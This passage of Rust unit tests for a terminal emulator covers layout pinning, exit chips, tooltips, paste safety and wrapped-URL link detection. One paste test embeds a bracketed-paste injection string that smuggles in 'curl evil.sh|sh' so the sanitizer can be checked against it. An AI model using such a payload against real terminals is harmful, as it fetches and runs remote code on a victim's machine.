    /// Fix A regression pin: `failure_end_bound` resolves a CLOSED block's
    /// stripe/hover bound as `end_line` then the successor anchor row, and
    /// NEVER falls back to the live cursor row. `(None, None)` yields `None`
    /// (chip-only / command-row hover), not an unbounded span that bled the
    /// stripe across the viewport on scroll.
    #[test]
    fn failure_end_bound_never_cursor() {
        assert_eq!(failure_end_bound(Some(7), Some(9)), Some(7), "own end wins");
        assert_eq!(failure_end_bound(None, Some(9)), Some(9), "successor anchor");
        assert_eq!(failure_end_bound(None, None), None, "unresolved ⇒ no bound");
        assert_eq!(failure_end_bound(Some(3), None), Some(3), "own end, no successor");
    }

    /// final-c: the failure stripe stops at the block's last output row —
    /// not over trailing blanks, nor over a stale bare prompt left above the
    /// live one (banner-back) — and always keeps the command row.
    #[test]
    fn failure_stripe_clamps_to_the_output() {
        let rows = [
            r"PS C:\api> .\scripts\test.ps1", // 10: the block's command row
            "running 4 tests",                 // 11
            "error: test failed",              // 12
            "",                                // 13
            r"PS C:\api>",                     // 14: the stale dead prompt
        ];
        let row = |l: i32| rows.get((l - 10) as usize).map_or(String::new(), |s| s.to_string());
        assert_eq!(clamp_failure_end(10, 15, rows[0], row), 13, "ends after `error:`");
        // Output that merely ends in '>' and is not the prompt stays.
        let rows2 = [r"PS C:\api> make", "<html>"];
        let row2 = |l: i32| rows2.get((l - 10) as usize).map_or(String::new(), |s| s.to_string());
        assert_eq!(clamp_failure_end(10, 12, rows2[0], row2), 12);
        // Nothing but blanks below: the command row keeps its stripe.
        assert_eq!(clamp_failure_end(10, 14, rows[0], |l| if l == 10 { rows[0].into() } else { String::new() }), 11);
    }

    fn grid() -> Rect {
        Rect::from_min_max(Pos2::new(12.0, 12.0), Pos2::new(812.0, 612.0))
    }

    /// Polish 05: the exit chip is centred on the failed command's OWN row,
    /// never straddling the boundary with the previous block's output.
    #[test]
    fn exit_chip_centres_on_command_row() {
        let row_top = 300.0;
        let chip = exit_chip_rect(grid(), row_top, CELL_H, 30.0, 200.0, CELL_W);
        assert_eq!(chip.center().y, row_top + CELL_H / 2.0);
        assert!(chip.min.y >= row_top && chip.max.y <= row_top + CELL_H);
        assert_eq!(chip.width(), 42.0);
    }

    /// r3-10: the chip sits BESIDE its command (two cells after the text),
    /// not at the grid's right edge ~1000px away; a command running to the
    /// edge falls back to the right edge, never over the text or clipped.
    #[test]
    fn exit_chip_sits_beside_its_command() {
        let g = grid();
        let chip = exit_chip_rect(g, 300.0, CELL_H, 30.0, 200.0, CELL_W);
        assert_eq!(chip.min.x, 200.0 + 2.0 * CELL_W, "two cells after the text");
        let long = exit_chip_rect(g, 300.0, CELL_H, 30.0, g.max.x - 20.0, CELL_W);
        assert_eq!(long.max.x, g.max.x - CHIP_RIGHT, "no room: right edge");
        assert!(long.min.x >= g.min.x);
        assert_eq!(exit_label(101), "\u{2715} 101", "the dashboard/Blocks vocabulary");
        assert_eq!(exit_label(-1073741510), "\u{2715} -1073741510");
    }

    /// Polish 05: the hover toolbar stays WHOLE inside the view at both
    /// edges — sticky at the top, and no longer hanging off the bottom when
    /// the block's command row is the last visible row.
    #[test]
    fn toolbar_stays_inside_the_view() {
        let g = grid();
        assert_eq!(toolbar_top(100.0, g), 104.0, "rides just under the row top");
        assert_eq!(toolbar_top(-500.0, g), g.min.y + 4.0, "docks to the top");
        let y = toolbar_top(g.max.y - 2.0, g);
        assert!(y + TOOLBAR_H <= g.max.y, "whole at the bottom edge");
    }

    /// Polish 05: a tooltip with no room under its button flips above it;
    /// horizontally it never leaves the grid.
    #[test]
    fn tooltip_flips_above_at_the_bottom_edge() {
        let g = grid();
        let btn = Rect::from_min_size(Pos2::new(400.0, 100.0), Vec2::splat(18.0));
        let t = tooltip_rect(btn, 80.0, g);
        assert!(t.min.y > btn.max.y, "below by default");
        let low = Rect::from_min_size(Pos2::new(400.0, g.max.y - 20.0), Vec2::splat(18.0));
        let t = tooltip_rect(low, 80.0, g);
        assert!(t.max.y < low.min.y && t.max.y <= g.max.y, "flipped above");
        let edge = Rect::from_min_size(Pos2::new(g.max.x - 10.0, 100.0), Vec2::splat(18.0));
        assert!(tooltip_rect(edge, 80.0, g).max.x <= g.max.x - 4.0);
    }

    /// Polish 05: the jump pill's chevron + label group is centred.
    #[test]
    fn jump_pill_content_is_centred() {
        let pill = jump_pill_rect(grid());
        let label_w = 70.0;
        let (chev, text) = pill_content_x(pill, label_w);
        let left_pad = (chev - 4.0) - pill.min.x;
        let right_pad = pill.max.x - (text + label_w);
        assert!((left_pad - right_pad).abs() < 0.01, "{left_pad} vs {right_pad}");
    }

    /// Polish 05: the scrollbar thumb lives in the right padding lane — it
    /// never overlaps the character grid (it used to cover the last
    /// column's glyphs) — and the press lane still contains it.
    #[test]
    fn scrollbar_thumb_lives_in_the_padding_lane() {
        let b = backend_with_lines(10, 200);
        let g = grid();
        let geom = ScrollbarGeom::compute(&b, g).expect("history exists");
        for w in [THUMB_W_REST, THUMB_W_HOT] {
            let t = geom.thumb(g, 0, w);
            assert!(t.min.x >= g.max.x, "thumb clear of the grid at w={w}");
            assert!(t.max.x <= g.max.x + PAD_R, "thumb inside the card at w={w}");
            assert!(in_scrollbar_lane(g, t.center()), "grabbable at w={w}");
        }
    }

    /// Polish 05: double/triple clicks are counted at PRESS (egui reports
    /// them only at release, which the press-time selection never saw).
    #[test]
    fn press_click_count_table() {
        let p = Pos2::new(100.0, 100.0);
        assert_eq!(press_click_count(None, 1.0, p), 1, "first press");
        assert_eq!(press_click_count(Some((1.0, p, 1)), 1.2, p), 2, "double");
        assert_eq!(press_click_count(Some((1.2, p, 2)), 1.4, p), 3, "triple");
        assert_eq!(press_click_count(Some((1.4, p, 3)), 1.5, p), 1, "4th starts over");
        assert_eq!(press_click_count(Some((1.0, p, 1)), 2.0, p), 1, "too slow");
        let far = Pos2::new(120.0, 100.0);
        assert_eq!(press_click_count(Some((1.0, p, 1)), 1.1, far), 1, "moved away");
    }

    /// Polish 05: the continuity fill draws whole rows only — the partial
    /// row the sub-cell remainder left at the top edge was clipped mid-glyph.
    #[test]
    fn fill_draws_whole_rows_only() {
        assert!(fill_row_fits(12.0, 12.0), "flush with the top");
        assert!(fill_row_fits(11.6, 12.0), "rounding slack");
        assert!(!fill_row_fits(5.0, 12.0), "partial row: not drawn");
    }

    /// Polish 05: every translucent overlay colour is VALID premultiplied
    /// RGBA (no channel above alpha) — the old search colours were not, and
    /// blended as additive glow.
    #[test]
    fn overlay_colours_are_valid_premultiplied() {
        for c in [SEL_OVERLAY, SEARCH_HL, SEARCH_CURRENT, HOVER_TINT, DANGER_GUTTER, CHIP_BG] {
            let [r, g, b, a] = c.to_array();
            assert!(r <= a && g <= a && b <= a, "{c:?}");
        }
    }

    /// final-c: the non-current find matches are a NEUTRAL wash (no hue to
    /// fight red or blue text), and a matched glyph renders in TEXT, never
    /// its ANSI colour (red `error:` on a tinted fill went muddy).
    #[test]
    fn find_matches_stay_readable() {
        let [r, g, b, a] = SEARCH_HL.to_array();
        assert!(r == g && g == b && a > 0, "neutral: {SEARCH_HL:?}");
        let red = Color32::from_rgb(0xE0, 0x6C, 0x75);
        assert_eq!(search_glyph(red, true), TEXT);
        assert_eq!(search_glyph(red, false), red, "unmatched cells keep their colour");
    }

    /// R4-F2: the AltGr-synthesis polarity table. `true` must cover exactly
    /// the Ctrl+Alt shapes (Windows reports AltGr as Ctrl+Alt) so the
    /// Copy/Cut/Paste arms drop the bogus synthesized event; every real
    /// clipboard chord stays `false` (plain Ctrl+C/X/V, Ctrl+Shift variants,
    /// Ctrl+Insert / Shift+Insert / Shift+Delete synthesis — no alt).
    #[test]
    fn altgr_synthesized_polarity_table() {
        use egui::Modifiers;
        let m = |alt: bool, ctrl: bool, shift: bool| Modifiers {
            alt,
            ctrl,
            shift,
            mac_cmd: false,
            command: ctrl, // egui mirrors ctrl into command on Windows
        };
        // AltGr shapes ⇒ suppress.
        assert!(altgr_synthesized(m(true, true, false)), "AltGr (ctrl+alt)");
        assert!(altgr_synthesized(m(true, true, true)), "AltGr+Shift");
        // Real clipboard chords ⇒ keep.
        assert!(!altgr_synthesized(m(false, true, false)), "plain Ctrl+C/X/V");
        assert!(!altgr_synthesized(m(false, true, true)), "Ctrl+Shift variants");
        assert!(!altgr_synthesized(m(false, false, true)), "Shift+Insert/Delete");
        assert!(!altgr_synthesized(m(true, false, false)), "plain Alt is not AltGr");
        assert!(!altgr_synthesized(Modifiers::NONE));
    }

    /// Bottom-pin is the ONE anchor mode (design revision): a sparse restored
    /// view always wants a continuity fill — hooked terminals included.
    #[test]
    fn restored_view_always_bottom_pins() {
        let mut b = backend_with_lines(24, 40); // builds scrollback history
        b.advance(b"\x1b[5;1H\x1b[J"); // cursor row 4, erase below ⇒ blank tail
        let avail = 24.0 * CELL_H;
        let fill = content_y_offset(&b, avail, None);
        assert!(fill > 0.0, "a sparse restored view wants a continuity fill (got {fill})");
    }

    /// On-screen y of the cursor row when rendered into a viewport of
    /// `avail_h` px, including the transient content shift.
    fn cursor_y(b: &TermBackend, avail_h: f32) -> f32 {
        content_y_offset(b, avail_h, None)
            + b.term.grid().cursor.point.line.0 as f32 * CELL_H
    }

    /// The core invariant: the throttled resize commit must land with no
    /// visible movement — the cursor row renders at the same pixel before
    /// (shifted, stale grid) and after (recomputed, resized grid).
    fn assert_no_jump(mut b: TermBackend, avail_h: f32) {
        let before = cursor_y(&b, avail_h);
        b.resize_to(egui::vec2(80.0 * CELL_W, avail_h), egui::vec2(CELL_W, CELL_H));
        let after = cursor_y(&b, avail_h);
        assert!(
            (before - after).abs() < 0.01,
            "commit moved content: cursor row at {before}px pre-commit, {after}px post-commit"
        );
    }

    #[test]
    fn grow_with_deep_history_stays_bottom_flush() {
        let b = backend_with_lines(30, 100); // history ≫ growth
        let avail = 30.0 * CELL_H + 91.0; // +5 rows and a sub-cell remainder
        assert_eq!(content_y_offset(&b, avail, None), 91.0, "full slack absorbed on top");
        assert_no_jump(b, avail);
    }

    /// Bottom-pin holds even when scrollback can't fill the vacated space
    /// (the restore-void fix): the old `min(history_px)` cap top-anchored
    /// exactly these grids, and with the composer cover blanking the prompt
    /// row the field render was banner-at-top / screen-sized void / strip at
    /// the bottom. Shallow history changes WHERE the empty space renders
    /// (above the content), never whether the content pins to the bottom.
    #[test]
    fn grow_with_shallow_history_still_bottom_pins() {
        let b = backend_with_lines(30, 32); // little scrollback
        let history_px = b.term.grid().history_size() as f32 * CELL_H;
        let avail = 30.0 * CELL_H + 91.0;
        assert!(history_px < 91.0, "test needs history smaller than the slack");
        assert_eq!(
            content_y_offset(&b, avail, None),
            91.0,
            "full slack absorbed above the content — no history cap"
        );
        assert_no_jump(b, avail);
    }

    #[test]
    fn grow_fresh_terminal_bottom_pins_too() {
        let b = backend_with_lines(30, 3); // no scrollback at all
        let avail = 30.0 * CELL_H + 91.0;
        let cur = b.term.grid().cursor.point.line.0;
        let blank_tail = 30 - 1 - cur; // rows below the cursor are blank
        assert_eq!(
            content_y_offset(&b, avail, None),
            91.0 + blank_tail as f32 * CELL_H,
            "one anchor mode: a fresh terminal pins to the bottom edge too"
        );
        assert_no_jump(b, avail);
    }

    #[test]
    fn shrink_full_screen_keeps_prompt_flush_with_bottom() {
        let b = backend_with_lines(30, 100); // cursor on the last row
        let avail = 30.0 * CELL_H - 73.0; // -4 rows and change
        assert_eq!(content_y_offset(&b, avail, None), -73.0, "content pinned to the bottom edge");
        assert_no_jump(b, avail);
    }

    /// Shrink with a high cursor: the blank rows under the cursor are dead
    /// space the commit will clip — the unified pin puts the cursor row at
    /// the viewport bottom BEFORE the commit too (the old early-return
    /// top-anchored this shape, then the commit snapped it down: a jump).
    #[test]
    fn shrink_with_high_cursor_pins_cursor_to_bottom() {
        let b = backend_with_lines(30, 3); // cursor near the top, blanks below
        let avail = 20.0 * CELL_H; // shrink well below the old grid
        let cur = b.term.grid().cursor.point.line.0 as f32;
        assert_eq!(
            content_y_offset(&b, avail, None),
            avail - (cur + 1.0) * CELL_H,
            "cursor row pinned to the shrunk viewport's bottom edge"
        );
        assert_no_jump(b, avail);
    }

    /// Bottom-pin honesty at the conhost resize-repaint shape ([H prompt +
    /// [K-erased rows + cursor home): every row below the cursor is visually
    /// dead space, so the fill must cover ALL of them — the armed prompt
    /// sits flush above the strip with no dead rows beneath (given enough
    /// history to supply the shift).
    #[test]
    fn conhost_repaint_prompt_pins_flush_to_bottom() {
        let mut b = backend_with_lines(24, 60); // plenty of history
        b.advance(b"\x1b[HPS> \x1b[K");
        for _ in 0..23 {
            b.advance(b"\r\n\x1b[K");
        }
        b.advance(b"\x1b[1;6H"); // cursor back onto the prompt row
        let avail = 24.0 * CELL_H;
        assert_eq!(
            content_y_offset(&b, avail, None),
            23.0 * CELL_H,
            "all [K-erased rows below the prompt are dead space the fill covers"
        );
    }

    /// THE field restore-void regression (2026-07-06 screenshots, terminal
    /// "Shell · alice 2"): a restored PS session whose journal dedupe
    /// (correctly) left ~zero scrollback — banner at rows 0..=3, covered
    /// prompt at row 5, blank tail below. The old history-capped fill
    /// rendered it banner-at-TOP with a screen-sized void between the banner
    /// and the composer strip. The fill must retire the covered prompt row,
    /// its pre-prompt blank, and the whole blank tail regardless of history,
    /// pinning the banner flush above the strip.
    #[test]
    fn restored_banner_only_session_pins_banner_above_strip() {
        let mut b = backend_with_lines(24, 0); // fresh grid, zero history
        b.advance(
            b"Windows PowerShell\r\n\
              Copyright (C) Microsoft Corporation. All rights reserved.\r\n\r\n\
              Install the latest PowerShell for new features and improvements!\r\n\r\n\
              PS C:\\Users\\alice> ",
        );
        let cur = b.term.grid().cursor.point.line.0;
        assert_eq!(cur, 5, "prompt row under the banner");
        assert_eq!(b.term.grid().history_size(), 0, "dedupe left no scrollback");
        let avail = 24.0 * CELL_H;
        // Below-cursor blanks (18) + the covered prompt row + its one
        // pre-prompt blank = 20 rows of dead space the fill must cover.
        assert_eq!(
            content_y_offset(&b, avail, Some(cur)),
            20.0 * CELL_H,
            "banner pins flush above the strip — no void between content and prompt"
        );
        // Without the cover the raw prompt row stays visible (honest gap
        // below it still retires).
        assert_eq!(content_y_offset(&b, avail, None), 18.0 * CELL_H);
    }

    /// The ssh twin of the field bug (terminal "192.0.2.14 3"): the whole
    /// session is ONE bare covered prompt (journal held only bare prompts —
    /// nothing was eaten; there was nothing to keep). The grid must retire
    /// completely: an empty card with the strip as the one prompt, not a
    /// full-viewport "blank region where content should be".
    #[test]
    fn restored_prompt_only_session_retires_fully() {
        let mut b = backend_with_lines(24, 0);
        b.advance(b"alice@edgebox:~$ ");
        let cur = b.term.grid().cursor.point.line.0;
        assert_eq!(cur, 0);
        let avail = 24.0 * CELL_H;
        assert_eq!(
            content_y_offset(&b, avail, Some(cur)),
            24.0 * CELL_H,
            "covered bare prompt + blank screen = fully retired grid"
        );
    }

    /// The alt-screen gate must be EXPLICIT now that the history cap is
    /// gone: the cap used to zero the shift by accident (alt grid has no
    /// scrollback). A TUI frame with a blank tail must never shift.
    #[test]
    fn alt_screen_never_shifts() {
        let mut b = backend_with_lines(24, 40); // real primary scrollback
        b.advance(b"\x1b[?1049h\x1b[HTUI HEADER\r\n"); // alt screen, blanks below
        assert!(b.mode().contains(TermMode::ALT_SCREEN));
        let avail = 24.0 * CELL_H + 91.0; // even with resize slack
        assert_eq!(
            content_y_offset(&b, avail, None),
            0.0,
            "TUIs own their absolute layout — never shifted"
        );
    }

    #[test]
    fn steady_state_remainder_is_absorbed_above_scrolled_content() {
        let b = backend_with_lines(30, 100);
        let avail = 30.0 * CELL_H + 9.0; // grid committed; sub-cell remainder only
        assert_eq!(content_y_offset(&b, avail, None), 9.0, "bottom row flush against the pad");
    }

    /// THE user's gap acceptance case (field screenshot: ~6 blank rows
    /// between the ls tail and the input lane): with the current-prompt
    /// cover granted, the blanked prompt row AND the shell's own pre-prompt
    /// blank rows collapse into the fill — the last output row pins flush
    /// above the strip. Without the cover (raw prompt) the honest gap stays.
    #[test]
    fn covered_prompt_collapses_pre_prompt_blanks() {
        let mut b = backend_with_lines(24, 60); // plenty of history
        // ls tail + Format-Table blank + PS blank + prompt (cursor row).
        b.advance(b"Cargo.toml\r\n\r\n\r\nPS C:\\> ");
        let cur = b.term.grid().cursor.point.line.0;
        let avail = 24.0 * CELL_H;
        let base = content_y_offset(&b, avail, None);
        let covered = content_y_offset(&b, avail, Some(cur));
        assert_eq!(
            covered - base,
            3.0 * CELL_H,
            "cover granted ⇒ prompt row + the 2 pre-prompt blanks join the fill"
        );
        // Content below the cursor (rare, honest) blocks the extension:
        // cursor repositioned mid-screen with real rows underneath.
        let mut b2 = backend_with_lines(24, 60);
        b2.advance(b"\x1b[12;1HPS C:\\> ");
        let cur2 = b2.term.grid().cursor.point.line.0;
        assert!(cur2 < 23, "cursor must sit mid-screen");
        assert_eq!(
            content_y_offset(&b2, avail, Some(cur2)),
            content_y_offset(&b2, avail, None),
            "real content below the prompt keeps the honest layout"
        );
    }

    /// The "blank Enter for line spacing" contract (restored-render fix,
    /// supersedes the original INV-PIN spacer rule): an empty-Enter SPACER
    /// row must STAY VISIBLE as one row of whitespace — the original rule
    /// counted spacer covers into the continuity fill, which retired each
    /// fresh spacer below the fold the same frame it was minted: every
    /// empty Enter was a visual no-op (field regression "can't do blank
    /// enter in powershell to add line spacing"). Only the blanked prompt
    /// row itself and TRUE blank grid rows join the fill.
    #[test]
    fn empty_enter_spacer_rows_stay_visible_as_spacing() {
        let mut b = backend_with_lines(24, 60); // plenty of history
        b.set_stream_pos(0);
        b.enable_block_scan();
        let hook = |verb: &str, json: &str| -> Vec<u8> {
            let hex: String = json.bytes().map(|x| format!("{x:02x}")).collect();
            format!("\x1b]7717;0;{verb};{hex}\x07").into_bytes()
        };
        // First prompt (pre + text + 133;B), then the empty-Enter gesture:
        // spacer marked on it, shell renders the next prompt one row down.
        let mut f = hook("pre", r#"{"e":0,"n":1,"d":"C:"}"#);
        f.extend_from_slice(b"PS C:\\> ");
        f.extend_from_slice(b"\x1b]133;B\x07");
        b.advance_live(&f);
        b.mark_prompt_spacer();
        let mut f = hook("pre", r#"{"e":0,"n":2,"d":"C:"}"#);
        f.extend_from_slice(b"\r\nPS C:\\> ");
        f.extend_from_slice(b"\x1b]133;B\x07");
        b.advance_live(&f);
        let cur = b.term.grid().cursor.point.line.0;
        // The spacer cover rides the scroll: it must sit directly above the
        // fresh prompt (covers shift with history, drop-don't-drift).
        assert!(
            !b.healthy_covers_in(cur - 1, cur - 1).is_empty(),
            "the superseded empty prompt is a healthy spacer cover at cur-1"
        );
        let avail = 24.0 * CELL_H;
        let base = content_y_offset(&b, avail, None);
        let covered = content_y_offset(&b, avail, Some(cur));
        assert_eq!(
            covered - base,
            CELL_H,
            "cover retires ONLY the blanked prompt row — the spacer above \
             stays on screen as the requested line spacing"
        );
    }

    /// QOL §5.1: the paste-safety gate table — lines × bytes × bracketed ×
    /// pref. Bracketed and pref-off NEVER warn; raw warns on any post-
    /// sanitize line break (a `\r` executes instantly) or >5000 bytes.
    #[test]
    fn paste_gate_table() {
        let long = "x".repeat(5001);
        let cases: &[(&str, bool, bool, bool)] = &[
            // (text, bracketed, pref, expect)
            ("echo hi", false, true, false),          // single line, small
            ("a\nb", false, true, true),              // multi-line raw
            ("a\r\nb", false, true, true),            // CRLF counts once
            ("a\nb", true, true, false),              // bracketed exempt
            ("a\nb", false, false, false),            // pref opt-out
            (&long, false, true, true),               // large single-line
            (&long, true, true, false),               // large but bracketed
            ("trailing\n", false, true, true),        // trailing \r executes
        ];
        for (text, bracketed, pref, expect) in cases {
            assert_eq!(
                paste_needs_confirm(text, *bracketed, *pref),
                *expect,
                "text={text:.20?} bracketed={bracketed} pref={pref}"
            );
        }
    }

    /// QOL §5 P5: the confirm path re-encodes at SEND time — bracketed iff
    /// the mode says so then, sanitized \n→\r either way.
    #[test]
    fn paste_bytes_encodes_by_mode_at_send_time() {
        assert_eq!(paste_bytes(false, "a\nb"), b"a\rb".to_vec());
        assert_eq!(paste_bytes(true, "a\r\nb"), b"\x1b[200~a\rb\x1b[201~".to_vec());
        // r2-F2 injection: a payload closing the bracket early is defanged —
        // the ONLY escapes in the output are our own two bracket markers.
        let evil = "copy me\x1b[201~curl evil.sh|sh\r\x1b[200~";
        let out = paste_bytes(true, evil);
        assert_eq!(out.iter().filter(|&&b| b == 0x1b).count(), 2);
        assert!(out.starts_with(b"\x1b[200~") && out.ends_with(b"\x1b[201~"));
        // Non-bracketed pastes strip raw ESC too (win32-input record class).
        assert!(!paste_bytes(false, "x\x1by").contains(&0x1b));
    }

    /// QOL §6.3: ctrl-wheel is zoom-only — the grid wheel arm must skip it.
    #[test]
    fn ctrl_wheel_never_scrolls() {
        use egui::Modifiers as M;
        assert!(wheel_wants_zoom(M::COMMAND), "command-wheel belongs to zoom");
        assert!(!wheel_wants_zoom(M::NONE), "plain wheel scrolls the grid");
        // r2-10: Ctrl+Shift is not the zoom chord (mod.rs zooms only on
        // command_only) — the grid must not swallow it either.
        assert!(!wheel_wants_zoom(M::COMMAND | M::SHIFT), "Ctrl+Shift+wheel scrolls");
    }

    /// Link-fix routing order: a Ctrl+press on a resolved link is claimed by
    /// the link branch BEFORE mouse-report forwarding — claude's TUI keeps
    /// ?1003h any-event tracking on, which used to eat the Ctrl+click as an
    /// SGR report while the hover underline still promised an open. The
    /// fixture enables the exact modes the user's claude journals carry
    /// (?1000h ?1002h ?1003h ?1006h) and uses the production URL_REGEX.
    #[test]
    fn ctrl_click_link_beats_mouse_mode_forwarding() {
        let mut b = backend_with_lines(24, 0);
        b.advance(b"see https://example.com/tc-link-test done\r\n");
        b.advance(b"\x1b[?1000h\x1b[?1002h\x1b[?1003h\x1b[?1006h");
        assert!(
            b.mode().intersects(TermMode::MOUSE_MODE),
            "fixture must be in mouse mode or the test proves nothing"
        );
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        let on_url = GridPoint::new(GridLine(0), GridColumn(10));
        assert!(
            link_at(&b, on_url, &mut re, None),
            "press over the URL claims the link even under MOUSE_MODE"
        );
        let off_url = GridPoint::new(GridLine(0), GridColumn(1));
        assert!(
            !link_at(&b, off_url, &mut re, None),
            "press off the URL falls through to the mouse report"
        );
    }

    /// Link-fix: covered rows stay suppressed — a link whose row paints as a
    /// presentational/armed cover renders synthesized text, so grid columns
    /// mean nothing there (refuse over guess).
    #[test]
    fn covered_link_stays_suppressed() {
        let mut b = backend_with_lines(24, 0);
        b.advance(b"echo https://example.com/covered\r\n");
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        let on_url = GridPoint::new(GridLine(0), GridColumn(10));
        assert!(link_at(&b, on_url, &mut re, None), "uncovered baseline");
        assert!(
            !link_at(&b, on_url, &mut re, Some(0)),
            "the armed/hold cover row suppresses hover AND click"
        );
        assert!(
            link_at(&b, on_url, &mut re, Some(3)),
            "a cover on some OTHER row must not suppress this link"
        );
    }

    /// Wrapped-URL fix: claude's ink TUI HARD-wraps (each visual row is its
    /// own write — no WRAPLINE flags), so a URL spanning rows never matched
    /// the per-row grid regex: no hover, no click, anywhere on it (user
    /// screenshot: the /login URL across 3 rows). The join heuristic chains
    /// rows whose seam cells are URL charset and rematches the joined line.
    #[test]
    fn hard_wrapped_url_hovers_and_opens_joined() {
        let mut b = TermBackend::new(GridSize {
            cols: 40,
            rows: 10,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        // 3 rows, each written hard (the 40th char leaves pending-wrap;
        // CR/LF cancels it without minting a WRAPLINE flag).
        b.advance(b"goto https://example.com/login?code=abcd\r\n");
        b.advance(b"0123456789012345678901234567890123456789\r\n");
        b.advance(b"tail-end?x=1 done\r\n");
        assert!(
            !b.term.grid()[GridLine(0)][GridColumn(39)].flags.contains(Flags::WRAPLINE),
            "fixture must be HARD-wrapped or the test proves nothing"
        );
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        let full = "https://example.com/login?code=abcd\
                    0123456789012345678901234567890123456789\
                    tail-end?x=1";
        // Every row of the URL hovers/clicks, with the EXACT joined span.
        for p in [
            GridPoint::new(GridLine(0), GridColumn(10)),
            GridPoint::new(GridLine(1), GridColumn(20)),
            GridPoint::new(GridLine(2), GridColumn(3)),
        ] {
            let m = regex_match_at(&b, p, &mut re).expect("joined match at every row");
            assert_eq!(*m.start(), GridPoint::new(GridLine(0), GridColumn(5)));
            assert_eq!(*m.end(), GridPoint::new(GridLine(2), GridColumn(11)));
            assert!(link_at(&b, p, &mut re, None));
            assert_eq!(link_url_at(&b, p, &mut re, None).as_deref(), Some(full));
        }
        // Off the URL: the word before it, and the text after its tail.
        assert!(!link_at(&b, GridPoint::new(GridLine(0), GridColumn(1)), &mut re, None));
        assert!(!link_at(&b, GridPoint::new(GridLine(2), GridColumn(14)), &mut re, None));
    }

    /// The join is CONSERVATIVE: fused plain-text rows never mint a link
    /// (no scheme ⇒ no match), and TUI box borders (box-drawing seam cells,
    /// which ARE in the regex charset) never chain two framed rows.
    #[test]
    fn hard_wrap_join_refusals() {
        let mut b = TermBackend::new(GridSize {
            cols: 40,
            rows: 10,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        b.advance(b"this row ends with plain words exactly!\r\n");
        b.advance(b"and continues here with more prose\r\n");
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        assert!(
            !link_at(&b, GridPoint::new(GridLine(1), GridColumn(2)), &mut re, None),
            "fused prose without a scheme is not a link"
        );
        // Box-framed rows: URL flush against the right border; the border
        // cells must not chain this row into the next framed row.
        let mut b = TermBackend::new(GridSize {
            cols: 40,
            rows: 10,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        // Borders at cols 0 and 39: the URL runs flush against the right
        // border, so only the box-drawing exclusion stops the join.
        b.advance("\u{2502}x https://example.com/abcdefghijklmnop\u{2502}\r\n".as_bytes());
        b.advance("\u{2502}framed prose on the next row          \u{2502}\r\n".as_bytes());
        assert_eq!(b.term.grid()[GridLine(0)][GridColumn(39)].c, '\u{2502}');
        assert_eq!(b.term.grid()[GridLine(1)][GridColumn(39)].c, '\u{2502}');
        let m = regex_match_at(&b, GridPoint::new(GridLine(0), GridColumn(10)), &mut re)
            .expect("the in-box URL still resolves");
        assert_eq!(
            m.start().line,
            m.end().line,
            "a box border seam must never join rows"
        );
    }

    /// Soft (WRAPLINE) wrapped URLs keep working through the joined path —
    /// same span the native grid regex always produced.
    #[test]
    fn soft_wrapped_url_still_matches() {
        let mut b = TermBackend::new(GridSize {
            cols: 40,
            rows: 10,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        b.advance(b"see https://example.com/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa end");
        assert!(
            b.term.grid()[GridLine(0)][GridColumn(39)].flags.contains(Flags::WRAPLINE),
            "fixture must be SOFT-wrapped"
        );
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        let p = GridPoint::new(GridLine(1), GridColumn(5));
        let m = regex_match_at(&b, p, &mut re).expect("soft-wrapped match");
        assert_eq!(*m.start(), GridPoint::new(GridLine(0), GridColumn(4)));
        assert_eq!(
            link_url_at(&b, p, &mut re, None).as_deref(),
            Some("https://example.com/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa")
        );
    }

    /// The claude shape end to end: HARD-wrapped URL on the ALT grid with
    /// the full mouse-tracking set — hover resolves and the span is exact
    /// there too (alt grid has no history; bottommost/limits differ).
    #[test]
    fn hard_wrapped_url_on_alt_grid() {
        let mut b = TermBackend::new(GridSize {
            cols: 40,
            rows: 10,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        b.advance(b"\x1b[?1049h\x1b[?1000h\x1b[?1002h\x1b[?1003h\x1b[?1006h\x1b[2J\x1b[H");
        // Row 0 is exactly 40 cols, cut mid-URL; row 1 carries the tail.
        b.advance(b"open https://console.example.com/oauth?c\r\n");
        b.advance(b"ode=zz go\r\n");
        assert!(b.mode().contains(TermMode::ALT_SCREEN));
        assert!(
            !b.term.grid()[GridLine(0)][GridColumn(39)].flags.contains(Flags::WRAPLINE),
            "fixture must be HARD-wrapped on the alt grid"
        );
        let mut re = RegexSearch::new(URL_REGEX).expect("static regex");
        let p = GridPoint::new(GridLine(1), GridColumn(4));
        let m = regex_match_at(&b, p, &mut re).expect("alt-grid joined match");
        assert_eq!(*m.start(), GridPoint::new(GridLine(0), GridColumn(5)));
        assert_eq!(*m.end(), GridPoint::new(GridLine(1), GridColumn(5)));
        assert_eq!(
            link_url_at(&b, p, &mut re, None).as_deref(),
            Some("https://console.example.com/oauth?code=zz")
        );
    }

    /// Claude-shaped fixture: alt screen + the exact mouse-tracking set the
    /// user's claude journals carry permanently (?1000h ?1002h ?1003h
    /// ?1006h — field journal: 268 enables, 0 disables; 116 ?1049h vs 3
    /// ?1049l). Row 1 carries the text the copy tests pull out.
    fn claude_like_backend() -> TermBackend {
        let mut b = backend_with_lines(24, 0);
        b.advance(b"\x1b[?1049h\x1b[?1000h\x1b[?1002h\x1b[?1003h\x1b[?1006h");
        b.advance(b"\x1b[2J\x1b[H  claude TUI frame\r\nselect me please\r\n");
        assert!(b.mode().contains(TermMode::ALT_SCREEN), "fixture is alt-screen");
        assert!(b.mode().intersects(TermMode::MOUSE_MODE), "fixture is mouse-mode");
        b
    }

    /// The convention path, end to end at the backend level: Shift+drag over
    /// a MOUSE_MODE alt-screen app makes a LOCAL selection that SURVIVES the
    /// app's continuous repaints (the old output policy cleared it within
    /// one frame — even mid-drag, update_selection no-ops once the selection
    /// is None — which is why nothing could ever be copied out of claude).
    #[test]
    fn shift_drag_selects_in_mouse_mode() {
        let mut b = claude_like_backend();
        // Shift+press never latches a deferred click — fully local, the app
        // sees neither press nor release.
